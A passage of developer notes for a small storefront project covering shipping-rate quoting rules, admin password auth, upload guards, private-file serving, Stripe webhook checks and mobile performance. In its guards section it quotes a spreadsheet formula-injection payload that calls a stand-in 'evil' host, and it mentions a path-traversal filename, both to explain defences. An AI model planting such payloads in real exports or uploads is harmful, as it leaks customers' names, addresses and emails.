the dimensional weight is already **12.4 lb**, so crossing it punishes *light, bulky* parcels
hardest — a 30 lb parcel can cross it and still bill on actual weight. Every order is safe in a box
of 1 cu ft or less, whatever it weighs.

**An order too heavy to price gets a manual quote — it is never blocked and never guessed at.**
Above `max_quotable_oz` (31 lb) an order needs the large box, which bills on volume rather than
weight and adds $25.50 in fixed fees; no weight-indexed ladder can price that. `needs_manual_quote()`
flags it, `shipping_cents()` returns **None rather than a number**, and `quote()` carries
`needs_manual_quote` plus a reason written in the buyer's terms. The order is still placed and still
holds its stock — it simply has no total yet, and Stripe checkout refuses it rather than being
handed a None amount.

`MANUAL_QUOTE_OVER_OZ` in `script.js` **mirrors `max_quotable_oz`**, with a parity test, the same
rule as the weight tables. `setCheckoutShipping()` is still the single writer and now has a third
mode: it shows *"Quoted by us"* and *"$X + shipping"* rather than a figure it does not have, and
the pay button asks for a quote instead of showing an amount nobody computed. Every call site must
pass the mode; a test fails if one cannot express it.

**Storage: `shipping_cents` is NOT NULL and this migration runner is additive and idempotent on
every boot**, so widening the column would need a table rebuild that cannot run that way. Migration
`005` adds `shipping_pending` instead: the zero stays to satisfy the constraint and the flag says it
is a placeholder. **Every path that renders a price must check it** — `$0.00` tells the buyer
shipping was free, which is the one wrong answer worse than no answer. `_pending()` in `server.py`
tolerates a row from before the migration, since `sqlite3.Row` has no `.get`.

**A table box must be at most 1 cu ft (1,728 cu in), and the binding band is the LIGHTEST one.**
`packaging_problem()` measures the largest table box against `max_exact_cu_in()` of the lightest
required band, not against the ceiling. An earlier version compared it to the 31 lb ceiling and so
passed a 1.84 cu ft candidate box: its dimensional weight is 22.9 lb, comfortably under 31, while
undercharging every band from a single tee up to 20 lb. **The undercharge lives at the light end.**
The 20.5 × 15.5 × 10 box fails for exactly that reason — it clears the 2 cu ft and 22 in limits but
bills as 22.9 lb to mid, far and territories whatever it holds, so a single-tee order to New York
would be charged $6.07 against a real cost of at least $15.84. Near is unaffected, since dimensional
weight never applies to zones 1–4.

**`packaging_problem()` gates go-live on a measured box.** Nothing in `packaging.boxes` counts until
`verified` is true, meaning someone put a tape measure on it. Without one, every rate silently
assumes the real parcel stays under 1 cu ft. Both failure modes above are **undercharges**, and an
undercharge comes out of the shop on every order — the one direction the round-up rule does not
protect against.

**Multi-package orders are not supported**, and `multi_package.supported` says so rather than the
gap being silently absent. It breaks at four layers: `shipping_cents(lines)` sums to one weight and
returns one price, `quote()` returns a single `weight_oz`, the orders table has one `weight_oz`
column, and `/api/labels.csv` emits one row with one weight per order. Two parcels cost two labels
and the table would charge for one. Whether it needs building depends on whether the largest real
box holds the deepest advertised bulk tier — a measurement, not a judgement.

**Box size does not affect weight-based Ground Advantage pricing** — verified, not assumed: 2 lb
to 90210 returned $6.03 in a 12x19x3 box (0.40 cu ft) and $6.03 in a 12x12x11 box (0.92 cu ft), two
different Cubic tiers. So the weight-based columns can be quoted in any convenient box and need no
packaging decision; only the Cubic bands depend on the package. Keep using **12 × 12 × 11** for
quoting: at 0.92 cu ft it forces Cubic into its dearest tier so the weight-based line is the one
shown, while staying under every surcharge threshold.

**Collect a whole column with `--session`, not one command at a time.** The file sets `dest` and
`box` once, then one row per weight with every service line comma-separated:

```
dest 98101
box 12x12x11
8    USPS/Ground Advantage/6.40, USPS/Ground Advantage Cubic/8.90
32   USPS/Ground Advantage/7.10, USPS/Ground Advantage Cubic/8.90
```

Rows are validated **against each other as well as against the file** — two rows can each be fine
alone and jointly impossible — and **nothing is written unless every row passes**, the same
all-or-nothing rule `apply_shipping_rates.py` uses. A column written with gaps looks complete and
is not.

**Never hand-enter a quote — use `python3 tools/record_quote.py`.** Every fault this table has
had was findable at collection time and was instead found days later: a UPS price filed as USPS, a
Cubic price filed as weight-based, a 2 lb rate above the 3 lb one, one figure carried across three
pounds. The tool refuses a quote that cannot be right and names the rule broken — unmapped ZIP, a
group quoted below its dearest zone, a service this table cannot hold, a package that triggers a
USPS surcharge (>22 in is $4.50, >2 cu ft is $21, dimensional weight above 1728 cu in to zones 5–9
at divisor 139), a price that breaks ladder monotonicity, or a disagreement with a cell already
filled. `--next` prints what to collect and how; `--record` writes the cell and its provenance only
if every check passes. **Record every service line on the screen, not just the one you would buy** —
one number cannot be checked against anything, several diagnose themselves.

**Pirate Ship shows only the winner of its own rate shopping.** Ground Advantage is one row, and
behind it Weight-Based competes with Cubic. There is no toggle. Cubic gets *cheaper as volume falls*,
so shrinking the box makes Cubic win harder — the instinct is backwards. To surface the weight-based
line, quote in a box as close to 1.0 cu ft as possible **without** exceeding it: that puts Cubic at
its dearest tier while staying under the 1728 cu in dimensional-weight threshold and the 22 in
length fee. Disqualifying Cubic by going over either limit contaminates the price instead of
revealing it.

**The tariff is NOT monotonic, and that is verified, not a bad quote.** At zone 6 the 1 lb rate is
$9.24 while 2 lb is $8.17 — both read off the screen with the weight field visible. USPS's published
ladder never inverts (zero non-monotonic pairs across 100 rows of the rate sheet), but every visible
row there is 21 lb or heavier; 1–20 lb is redacted, and those rows carry Pirate Ship's
below-Commercial pricing. The discount is uneven between bands — 22.8% off at sub-1-lb against 4.0%
at 1 lb — and a non-uniform discount on a monotonic list price inverts adjacent bands. It is a
negotiated-rate artefact, and it is real. **My monotonicity rule was an assumption treated as a law
and it rejected a correct quote three times.** It is now an acknowledged-exception rule: an inversion
is still an error by default, since it is almost always a bad quote, but a verified pair goes in
`verified_anomalies` with its evidence — `record_quote.py --anomaly "<evidence>"` writes both.

**`zone_rate_cents()` charges the CHEAPEST rate at or above the parcel's band**, not its own band's.
A shop may always declare a heavier weight than it ships, so the true cost of a 1 lb parcel to
zone 6 is the 2 lb rate of $8.17. That is the real cost *and* the cheapest honest price for the
buyer, and it makes the **charged** ladder monotonic even where the tariff is not. Operationally:
when buying that label, declare 2 lb — $1.07 saved per parcel in that band.

**A band must lie inside the bracket its filled neighbours impose**, and `record_quote.py` says so
in those terms. Monotonicity catches the same faults but reports them as "band X is cheaper than
band Y", which names one of the two and leaves you to work out which. A bracket is actionable: the
1 lb zone 6 rate must be at least $6.07 and at most $8.17, so $9.24 is impossible **whatever $9.24
turns out to be** — no theory about its origin required. Which of a conflicting pair to doubt is
then settled on provenance, not preference.

**A quote whose weight field was not visible on screen is never recorded**, however plausible the
price looks. Two figures have now been wrong in exactly that condition — $7.03 reported as 2 lb but
really the 5 lb rate, and $9.24 reported as 1 lb but really the 3 or 4 lb one — and both read as
perfectly ordinary prices in isolation. Each was caught only because it landed on, or above, a band
it could not belong to. The screenshot has to show the weight and the price together.

**The discount off advertised is NOT uniform across bands.** The July 2026 change made sub-1-lb
flat and cut it far harder than the pound bands, so a sub-1-lb cell sits ~22% below advertised while
1 lb sits far less. A check that pooled every band into one expected discount refused a $9.24 quote
at 1 lb zone 6 for being "only 4% off" — judged against sub-1-lb evidence it had nothing to do with.
It reproduced exactly and was almost certainly correct. Only a verified cell in the **same band** is
evidence about that band.

**Quotes are checked against the published advertised rate.** `advertised_reference` in
`shipping_rates.json` holds Pirate Ship's public sub-1-lb and 1 lb rates for all nine zones — the
only rows not redacted in our weight range. They may **never** fill a cell; they are a ceiling. Both
verified sub-1-lb cells sit ~22% below advertised, so `record_quote.py` refuses a price at or above
advertised (impossible for a below-Commercial account) and one less than `MIN_PLAUSIBLE_DISCOUNT`
(10%) below it. That caught a $9.24 quote at 1 lb zone 6 against $9.63 advertised — a 4% discount,
the shape of a retail line — **on its own row**, where the monotonicity check needed a neighbouring
band to contradict it and only fired after a whole session had been quoted.

**The published Pirate Ship rate spreadsheet is not a source of rates.** Everything above 1 lb reads
"Less than …" rather than a number, because they may not advertise below-Commercial pricing, and the
whole Cubic sheet is redacted the same way. What it does print are advertised rates, not this
account's — it lists 5–8 oz zone 4 at $7.46 where the real quote was $5.83. It is still worth
reading: it independently confirms sub-1-lb is flat across 1–4/5–8/9–12/13–15.99 oz, gives the
dimensional divisor as 139, and shows zone 8 and zone 9 at identical prices in both visible rows.

**A three-digit prefix is not a place — check every destination with `--check <ZIP>` before
quoting.** Birmingham AL is 352 (zone 7, far) and Tuscaloosa AL is 354 (zone 6, mid); they are an
hour apart and fall either side of the mid/far line. Reading prefixes off the worklist and
substituting a city you recognise is how a whole column gets quoted to the wrong zone, and the
quoting is finished before anything notices. That happened. `--check` answers zone, group, whether
it is that group's dearest zone, and what the group still needs — one command, before any quoting.

**The zone map has been checked against an outside source once.** Pirate Ship independently
reported zone 7 for 35203, matching the chart import exactly. Until then the map rested entirely on
the PDF extraction.

**A banded group must be quoted at its dearest zone** — near 4, mid 6, far 8, territories 9. One
price covers the whole group, so quoting lower ships every order beyond it below cost, silently.
`worst_case_zone()` derives this from `zone_map`, and `unverified_cells()` rejects a cell quoted
below it.

**Zone 9 is its own group, `territories`.** Prefix 969 — Guam, Palau, the FSM and the Marshall
Islands, and the only zone 9 prefix in the chart — used to sit inside `far` alongside zones 7 and 8.
One price per group meant a choice between charging the whole east coast a Pacific-territory rate
and shipping every 969 order below cost. Splitting it lets zones 7–8 be quoted at zone 8, their real
worst case, while 969 carries its own verified rate. `territories` is USPS's own label: the
published chart heads that column "Territories" where the others read mileage bands.

**The group list is DERIVED from `zone_groups`, never hardcoded.** `group_names()` in `db/orders.py`
returns them ordered by lowest zone, so the "postage never falls as the destination gets further"
check walks outward correctly. Four files used to carry `("near", "mid", "far")` as a literal —
exactly the shape of the category-weight bug, where adding a group leaves copies quietly pricing
three while the data describes four, and a missing key reads identically to "no rate yet". A test
greps those files and fails on the literal.

**`shipping_rates.json` is in `PRIVATE_FILES`.** The browser never reads it — the cart prices off the
flat ladder and the checkout figure comes from `/api/shipping/quote` — so serving it is pure downside.
It holds negotiated rates and the shipping origin ZIP. Note this stops the *storefront* serving it;
the file is still tracked in a public repo by design, since it is the project's data.

**Rate table or rate API?** [SHIPPING.md](SHIPPING.md) has the worked answer: **keep the table, fix
the box, skip the API.** There is no Shippo integration in this repo and there should not be one yet.
Pirate Ship rate shops weight-based Ground Advantage against Cubic and sells the winner, so the
shop's real cost is `min(weight_based(lb), cubic(box))` — confirmed on screen, weight-based at 3–5 lb
and Cubic from 6 lb up in the same box. For a **fixed** package that is still a function of weight
alone, which is exactly what the existing table indexes on. So `rate_basis` becomes
`cheapest_available`, `quoted_for_package` names one measured box, and each cell holds whichever
service Pirate Ship showed cheapest — quote equals cost by construction, with no key, no dependency
and no per-call billing. `package_problem()` refuses a rate-shopped table with estimated or missing
dimensions, and `unverified_cells()` refuses a cell quoted for a different box. Shippo only becomes
right if box size stops being standard; and if it is ever adopted, labels move there too, or the
quote and the charge drift apart across a company boundary.

## Shipping labels (Pirate Ship)

**Pirate Ship has no API** — that is a deliberate product decision on their end, not a missing
credential, so labels cannot be bought programmatically. Their supported bulk path is spreadsheet
upload with a field-mapping step, and `GET /api/labels.csv` emits exactly that: one row per order
with Name / Email / Address 1 / Address 2 / City / State / Zip / Country / Weight (oz) / Items.
Add `?unshipped=1` to skip orders whose status starts with "Shipped". Orders placed before the
address split are skipped, since they have no label-ready address.

Never ask for or handle the owner's Pirate Ship credentials — they download the CSV and upload it
themselves.

## Admin dashboard

[admin.html](admin.html) at `/admin.html` — a standalone page for managing the catalog. It shares
no CSS or JS with the storefront, so nothing done there can change how a customer sees the site.

**Auth — password, hashed.** The owner sets their own password on first visit; there is no default
and no seeded credential anywhere in the repo. It is stored only as **PBKDF2-HMAC-SHA256, 600,000
iterations, 16-byte random salt** in `admin_auth.json` (mode 0600, gitignored, in `PRIVATE_FILES`).
The plaintext is never written, logged, or returned — it exists only for the moment it is verified.

Login exchanges the password for a **session token**, held in memory server-side with a 12h TTL, so
the deliberately-slow hash runs once per login rather than on every request. Restarting the server
signs everyone out, which is the right default here and avoids a second secret on disk. The
dashboard keeps the *session token* — never the password — in `sessionStorage`.

- `GET  /api/admin/status` — unauthenticated, and deliberately so: the login screen has to know
  whether a password exists before anyone can log in. Returns only that one bit plus any lockout.
- `POST /api/admin/setup` — first password. **Closes permanently once one is set**, so it can't be
  used to take over an existing install.
- `POST /api/admin/login` — password in, session token out.
- `POST /api/admin/password` — needs a live session **and** the current password, so someone at an
  unlocked browser still can't lock the owner out. Signs out every other session on success.
- `POST /api/admin/logout`.

**Brute force:** 8 wrong attempts per client address locks that address out for 15 minutes, and the
correct password is refused during the lockout too. `hmac.compare_digest` on the derived key keeps
a near-miss from being distinguishable by timing. The error is always "Incorrect password." — never
which half was wrong.

Forgotten password: delete `admin_auth.json` and restart. The dashboard returns to its first-run
screen. That is also the only reset, by design — there is no recovery path that doesn't involve
filesystem access to the machine.

**Endpoints** — all admin-only:

- `GET  /api/admin/check` — verify a token without pulling the catalog
- `GET  /api/admin/data` — `{products, pricing}`, both files in one response
- `GET  /api/admin/images` — every file in `images/`, for the picker
- `POST /api/admin/save` — `{products, pricing}`; validates, backs up, then writes both
- `POST /api/admin/upload?name=<filename>` — raw file bytes as the body, saved into `images/`

**Uploads take the raw File as the request body**, not `multipart/form-data` — the browser can post
a `File` directly and the stdlib never has to parse a multipart envelope. `?name=` carries the
original filename, and the response returns the repo-relative path the file was written to.

Three guards, and all of them matter because `images/` is served by the static handler:

- **Extension whitelist** (`.jpg .jpeg .png .webp .gif`) — this is what stops someone with the
  token dropping a `.py` or `.html` file into a directory the server hands out.
- **Magic-byte check** — a shell script renamed to `.jpg` is rejected, so the extension can't be
  the only thing vouching for the content.
- **12MB cap**, enforced before the body is stored.

**Photos are optimized in the browser before upload**, not on the server. A phone photo is 4032px
and several MB; the biggest the storefront ever shows one is a lightbox on a retina screen.
`optimizeImage()` in `admin.html` caps the long edge at `MAX_EDGE` (1600) at `JPEG_QUALITY` (0.85)
— a 4032x3024 / 1797KB shot lands as 1600x1200 / 184KB, a 90% saving.

It runs client-side for a reason: server-side would mean Pillow (the project has zero dependencies)
or `sips` (macOS-only, and this repo is edited from a Windows PC too, where it would silently do
nothing). The browser also gets two things for free that matter for iPhone photos:

- **HEIC decoding.** Safari decodes it natively and the canvas re-encodes to JPEG, so the server
  never sees a format it can't handle. The file picker accepts `.heic/.heif` for that reason.
- **EXIF orientation.** A portrait iPhone photo is stored landscape with a "rotate 90" tag.
  `decodeOriented()` asks for `imageOrientation: "from-image"`, so the pixels are rotated before
  scaling — without that, browsers whose default is `"none"` produce a sideways product shot.

Rules it follows, each with a test in the browser console history:

- **Aspect ratio is one scale factor applied to both edges**, so it can't drift. A 6000x1000
  panorama comes out 1600x267.
- **Never upscales.** A 400x300 image is left at 400x300.
- **Alpha is never flattened onto black.** PNG/GIF/WebP sources go out as WebP (or PNG), only
  photos become JPEG.
- **Animated GIFs pass through untouched** — canvas would keep the first frame and discard the rest.
- **Anything it can't decode is uploaded unchanged** rather than throwing, leaving the server's
  extension and magic-byte checks to make the final call.
- If nothing was resized and the re-encode came out *larger*, the original is kept.

Filenames are reduced to `basename` and stripped to `[A-Za-z0-9._-]`, so `../../etc/evil.png`
lands as `images/evil.png` rather than escaping the directory. An upload never overwrites: a
colliding name gets `-2`, `-3` appended, because another product may still point at the old file.

**products.json and pricing.json are written together or not at all.** They reference each other by
product name; saving one without the other is how a product ends up priced at zero. Every save
timestamps a copy of both into `backups/` (gitignored) first.

**Secrets can't be committed.** `.gitignore` covers `admin_auth.json`, `*.key`, `*.pem`, `.env*`
and `secrets.json`, but `.gitignore` is only a default — `git add -f` walks straight past it. The
real stop is `tools/pre-commit`, which rejects a commit containing any of those paths and also
catches a `"hash"`/`"salt"` pair pasted into a tracked file. **`.git/hooks` is not version
controlled, so cloning does not bring the hook with it** — run `sh tools/install-hooks.sh` once on
each machine, including the Windows PC.

`validate_catalog()` in [server.py](server.py) rejects a bad payload before anything is written —
duplicate ids or names, unknown categories, non-numeric prices, negative or non-integer quantities,
empty size lists, bad status values. The dashboard validates too, but the server is the only thing
between a hand-rolled POST and the catalog, so the rules live in both.

**The quantity ladder is never invented by the dashboard.** Tier inputs are generated from the
product's real ladder in `pricing.json`, so a shirt shows four boxes (1/5/10/20) and keeps all four
on save. Renaming a product moves its pricing entry with it; deleting one removes its entry.

Writes go through `save_json_pretty()`, which writes to a temp file and `os.replace`s it — atomic,
so a crash mid-write can't leave a truncated catalog — and keeps the files indented and diffable.

## Landed cost (foundation)

`costs.json` holds what stock actually costs: supplier price, freight allocation, fees, and the
landed cost that falls out of them. It is **private and never committed** — it is in
`PRIVATE_FILES` (so `/costs.json` 404s) and in `.gitignore`, and `tools/pre-commit` blocks it even
when forced. **The GitHub repo is public and `products.json` is fetched by every visitor**, which
is exactly why cost data does not live in either.

Keyed by the product's **`id`**, not its name, so renaming a product never orphans its costs.

- `itemCost`, `shippingPerUnit`, `extraFeesPerUnit` — per unit, entered by hand for now.
- `shippingMethod` — `air` / `sea` / `other` / `null`.
- `landedCostPerUnit` — **derived**, recomputed by `recompute_landed_costs()` on every save. Never
  hand-edit it; a typed value is overwritten. **A null in any input yields a null total**, not a
  low one: "not entered yet" and "costs nothing" are different, and conflating them misprices
  stock.

`shipments` in the same file is the structure the future allocator will read: name, date, method,
`totalShippingCost`, `totalFees`, `allocationBasis` (`units` / `value` / `weight`) and
`lines[{productId, qty, unitCost}]`. **Nothing is allocated automatically yet** — the per-unit
figures above are still typed in. `allocationBasis` is recorded now so the split is an explicit
choice later rather than an assumption baked into whoever writes the allocator.

`validate_costs()` rejects negative or non-numeric money, unknown shipping methods, duplicate
shipment ids, and a shipment line pointing at a product that no longer exists — that last one
matters because such a line would silently drop its share of the freight when the allocator runs.

The dashboard shows all of this in a **Cost & landed cost** section in the product editor, with the
landed figure computed live and read-only, plus a `Landed` column in the product list. Nothing
cost-related is rendered on the storefront.

## Serving private files

`server.py` uses `SimpleHTTPRequestHandler`, which serves the whole project directory. `PRIVATE_FILES`
blocks the data files (and any dotfile) with a 404 before the static handler ever sees the request —
without it, `orders.json` hands customer names, emails and shipping addresses to anyone who guesses
the URL. **Any new file holding customer data must be added to that set.** Reach order data through
`/api/orders` (scoped to one email) or `/api/labels.csv`.

`stripe_config.json` is in that set too. The webhook signing secret in it is as dangerous as the
API key: anyone holding it can forge a "payment succeeded" event and have the shop ship for free.

## API (server.py)

All responses are JSON; all writes are guarded by one global lock and persisted to gitignored JSON
files in the repo root (`clicks.json`, `bids.json`, `orders.json`, `subscribers.json`).

- `GET  /api/stats` — click counts by product name
- `POST /api/click` — `{name}`, increments
- `GET  /api/bid?item=` / `POST /api/bid` — `{item, amount, name}`, rejects bids at or below current
- `GET  /api/orders?email=` / `POST /api/order` — `{email, items, subtotal, shipping, total, weight_oz, ship_to}`, where `ship_to` is `{name, address1, address2, city, state, zip, country}` split into separate fields so the label CSV can map them
- `GET  /api/labels.csv[?unshipped=1]` — Pirate Ship bulk-upload spreadsheet
- `POST /api/subscribe` — `{email}`, newsletter signups from the `#signup` section
- `GET  /api/payments/config` — `{payments_enabled, mode}`; one bit and a mode, never a key
- `POST /api/checkout/session` — `{email, ship_to, items:[{name,size,qty}]}` → a Stripe Checkout URL
- `POST /api/stripe/webhook` — signature-verified payment events; **this is what marks an order paid**
- `GET  /api/checkout/status?ref=` — order state for the return page, read from the database

This is a dev-grade backend: flat files, no auth, no validation beyond the basics, single process.
Anything real (payments, an admin view, sending mail) needs a proper backend behind it.

## Known TODOs

- **Payments: Stripe Checkout is wired up in test mode and NOT deployed.** What is left is the
  owner's call, not code: supply live keys, set `POC_ALLOW_LIVE_PAYMENTS=1`, register the webhook
  endpoint on the real domain, and approve a deploy. See [STRIPE.md](STRIPE.md). Without keys the
  site still runs the reserve-and-DM flow, and there are still no card fields anywhere — hosted
  Checkout is what keeps it that way. Claims in the checkout copy must stay things the page really
  does; `applyPaymentCopy()` swaps every one of them with the flow.
- **Shipping: the flat `SHIPPING_TIERS` ladder is cart-only now, and that closed both of its
  problems at checkout** (weights correct as of `844518a`; worksheet in [STRIPE.md](STRIPE.md)).
  Those prices are national-average placeholders nobody quoted, and the ladder has no 4, 6, 7, 8
  or 9 lb band — it jumps 3→5→10 — so a 12-shirt order at 5.4 lb was quoted the 10 lb rate of
  $17.00, as were 2 pairs of shoes, 3 bags, and 2 bags + 4 shirts. Neither reaches a charged price
  any more: the checkout panel shows a verified zone rate or sends the order to a manual quote, and
  the cart's figure is labelled *Estimated*. What is left is coverage, and none of it blocks
  launch — see `python3 tools/shipping_gaps.py`. **Category weights are still estimates — use a
  scale before real money**, and the per-unit volumes in `assumed_unit_cu_in` have never been
  measured at all.
- Resend: `/api/subscribe` has a TODO for the welcome email and drop announcements; account/API key
  not set up yet.
- **Photo quality and provenance.** The workbook shots max out at ~420px, which is soft for a
  storefront card. They are also clearly supplier/wholesale images rather than own photography:
  `shoe-silver-white.jpg` has size quantities ("42*1 43*1 44*3 45*2") burned into the frame and
  another brand's box visible behind the shoes, and `backpack-green.jpg` carries resale-listing
  zoom-icon chrome in its corners. Own photography would fix the resolution, the overlay text, and
  any third-party copyright question in one pass.
- **Photo discrepancy on the Cough Syrup tees.** `IMG_7806/7807/7817.jpeg` (higher res, ~1200px,
  committed earlier) show a *different* graphic — plain block text — than the workbook photos
  anchored to those same three rows, which show the "PERSONA" graphic. One set is wrong for those
  listings. The workbook photos are wired up because they are row-anchored; needs the owner to say
  which is correct.
- **Brands for Shoes and Backpacks** — the workbook lists only colorway/color for those 11 cards, so
  they render `[brand?]`. Needs the owner to supply them. The green backpack photo shows a Goyard
  chevron pattern and the sneaker photo has a Bottega Veneta box in frame, but neither is confirmed
  — do not write a brand into a listing off a photo without the owner saying so.
- **Pricing** — stock is priced $28–$75, but the stated positioning is designer at plain-tee prices.
  Repricing pass still outstanding. The mechanism is now in place (see Pricing above); every tier is
  seeded to the current price, so the numbers themselves are what's left to decide.
- **Authenticity proof is post-purchase only.** At these prices buyers will assume counterfeit, so
  the site should explain the subsidy and the receipt guarantee up front; nothing on the page does
  that yet.

## Guards that must not be removed

Three defences found missing in a project-wide audit. Each is cheap and each closes a path that a
disabled button alone does not.

- **`addToCart()` refuses a sold-out style itself.** The buttons are disabled for `status: "sold"`,
  but the function had no guard, so a stale page or any future caller walked a sold item into the
  cart. It returns `"unavailable"`; the button-label map must keep an entry for that value or the
  button renders `undefined`.
- **`loadCart()` drops lines whose product is now sold or whose size has no units.** It previously
  dropped only lines whose style or size had vanished, so a cart saved in `localStorage` before a
  sell-out survived and carried an unavailable item to checkout.
- **Deleting a product clears its lines from every shipment.** `validate_costs()` rejects a
  shipment line pointing at an unknown `productId` — correct, but without the dashboard cleaning
  those lines the delete failed with "unknown productId", an error the owner cannot act on. The
  confirm dialog now names the affected shipments, and a failed publish restores them.

- **The webhook verifies signatures and amounts before anything moves.** Either check failing means
  the order stays pending: an unsigned or forged event is a 400, and an amount or currency that
  does not match the order is accepted with a 200 (so Stripe stops retrying) but deliberately not
  acted on. Removing either check turns "someone can POST JSON at your server" into "someone can
  order free merchandise".

- **`/api/labels.csv` neutralises spreadsheet formulas.** Every name and address line in that
  export is typed by a customer at checkout, and the owner opens the file in Excel or Sheets and
  uploads it to Pirate Ship. A cell beginning `=`, `+`, `-`, `@`, tab or CR is parsed as a
  **formula** by every major spreadsheet, so a buyer named `=HYPERLINK("http://evil/?x="&A1,"hi")`
  gets code running in the owner's spreadsheet with every other customer's name, address and email
  in scope. `csv.writer` does not help — it quotes delimiters so the file *parses* correctly, but
  the danger is in how it is *interpreted* afterwards. `csv_safe()` prefixes a leading trigger with
  an apostrophe, which every spreadsheet reads as "the rest is text". A real address never starts
  with one of those characters, so it only fires on input that was already malformed. Admin auth on
  the endpoint limits who can *trigger* the export, not who can *plant* the payload — any buyer can.
  **A new column added to that row must go through `csv_safe()`**; `tests/test_label_csv.py` reads
  the source and fails if a `ship_to` field is written raw.

**The pre-commit hook needs updating whenever a new secret file is introduced.** It is a fixed list
of filenames, not a rule: `costs.json` was added to the repo and the hook happily committed it
until the pattern was extended. Anything new that holds credentials or business data goes in
`tools/pre-commit`, `.gitignore` and `PRIVATE_FILES` together. `stripe_config.json` was added to
all three when Stripe went in, and the hook also greps for a bare `sk_`/`whsec_` string pasted into
any tracked file.

**Cross-platform:** every path goes through `os.path.join`, there are no shell-outs and no absolute
paths, so the server runs unchanged on Windows. One caveat: `os.chmod(..., 0o600)` on
`admin_auth.json` and `costs.json` is largely a no-op on Windows, so those files rely on the user
profile's own ACLs there rather than POSIX permissions.

## Never poll on a timer

`refreshBidState` used to run on `setInterval(..., 6000)`. On iOS Safari a recurring fetch never
lets the page-load indicator go idle, so the spinner in the address bar turned **forever** on a
phone even though the page had fully rendered and `window.load` had fired. It looked like a broken
site; nothing was broken.

Confirmed by A/B on the LAN — two instrumented copies of this exact build on separate ports, the
only difference being that one line. The spinner stopped only on the build without it.

The bid figure now refreshes on load and on `visibilitychange`. That covers when a viewer can
actually see it change, and coming back to the tab was always the moment that mattered.

**Don't reintroduce a timer that touches the network** — not for bids, stock counts, or anything
else. If live updates ever genuinely matter, the answer is a push (SSE/WebSocket) opened on user
intent, not a poll, and it needs testing on a real iPhone before it ships.

## Mobile performance

Everything expensive about the visual treatment is GPU compositing, not JS or image weight — JS
renders in ~1ms and the product photos are already well compressed (re-encoding them makes them
*larger*; only `logo.png`/`skyline.png` benefited, and those ship as lossless, pixel-identical WebP
with the PNGs kept as fallbacks).

A single `@media (hover: none)` block at the **end of styles.css** turns off the four costly effects
on touch devices. It's gated on hover, not width, so a desktop browser at any window size keeps
everything; a phone gets none of it. What it drops, and why:

- `.noise` — a viewport-sized `mix-blend-mode: overlay` layer forces the whole page to re-composite
  through a blend every frame.
- every `backdrop-filter` — the sticky header and fixed footer re-blur their backdrop on each scroll
  frame. Each background's **opacity steps up** to replace the separation the blur provided, so the
  colour reads the same.
- the skyline drift — the two bands are 192k and 383k pixels of permanently animating layer, so the
  GPU never idles. The city stays put and keeps its opacity; only the motion stops.
- `.tilt` — driven entirely by `mousemove`, which a touch screen never fires, so it renders nothing
  while `will-change` pins all 45 `.tilt` elements onto their own layers. `initTilt()` has a
  matching `(hover: none)` bail-out so the listeners and glow divs aren't created either.

Net effect on a phone: **55 promoted layers / 5.09 megapixels → 8 / 0.56.**

`introOncePerSession()` adds the same gate to the reveal: desktop replays it on every load
(`INTRO_ONCE_PER_SESSION` stays `false`), touch devices play it once per session. The animation
itself is unchanged.

Two more things that are invisible everywhere and apply to both builds:

- **`server.py` caches images.** Blanket `no-store` meant a phone re-downloaded ~424KB of unchanged
  photos on every load. Images now send `no-cache` — kept and revalidated, so they come back as
  bodyless 304s — while markup, code and JSON stay `no-store` so edits appear immediately.
- **Fonts are self-hosted in `fonts/` — the site makes zero external requests.** They came from
  fonts.googleapis.com until a phone on Wi-Fi with no route to Google exposed the cost: that
  stylesheet is render-blocking, so Safari waited out WebKit's stylesheet timeout before painting.
  Measured on the LAN with the font host pointed at an unroutable address, **75,023ms to
  DOMContentLoaded against 31ms** with the request gone. `fonts/fonts.css` holds Google's own
  `@font-face` blocks with the `url()` rewritten — same weights, same `unicode-range`, same
  `font-display: swap` — and is linked **before** `styles.css` so the faces are declared when the
  rules using them parse. Only latin and latin-ext are included; see that file's header for why,
  and re-run the download rather than hand-editing if the weights change.
- Never reintroduce a third-party host on the critical path. A storefront demoed off a laptop has
  to render on a network with no internet at all.

## Style

- Dark, editorial, high-contrast. Space Grotesk + JetBrains Mono, loaded from Google Fonts.
- Colors come from the `:root` custom properties in [styles.css](styles.css:3) — use the tokens,
  don't hardcode hex values.
- Copy voice is lowercase, terse, streetwear ("second hand. first pick.", "gone when it's gone").
- Both CSS and JS honor `prefers-reduced-motion` — keep new animation behind those checks.
- **Responsive header.** The header is one flex row (logo + nav + cart/orders + follow) needing
  ~676px. Under 820px it becomes two rows — identity and actions on top, the section nav on its own
  horizontally scrollable strip — and under 420px the "Follow" wordmark collapses to its icon.
  Before this, a phone viewport pushed the cart and orders buttons off-screen entirely, so they were
  unreachable. Re-check those two buttons stay on-screen after any header change.
- **Cart rows wrap under 560px.** Thumbnail, name, stepper, price and remove on one flex line left
  the product name about 52px wide — one word per line, a ~250px-tall row. `.checkout-item` now
  wraps there, `.checkout-item-info` taking `calc(100% - 56px)` so the controls fall to a second
  line indented past the thumbnail. Re-check a long product name on a phone after touching that row.
- The per-line price is a **column**, not two inline figures: side by side, the struck retail price
  and the charged one nearly double the cell's width, and the row pays for it out of the name.
- The featured stack positions cards with fixed 320px pose math in JS, so `.stack-wrap` is clipped
  under 820px to stop the spread widening the document. Changing `STACK_CARD_WIDTH` means
  re-checking narrow viewports.
- Match the existing idiom: template literals for rendering, `document.getElementById`, section
  banner comments (`// ---------- name ----------`), comments that explain *why*, not *what*.
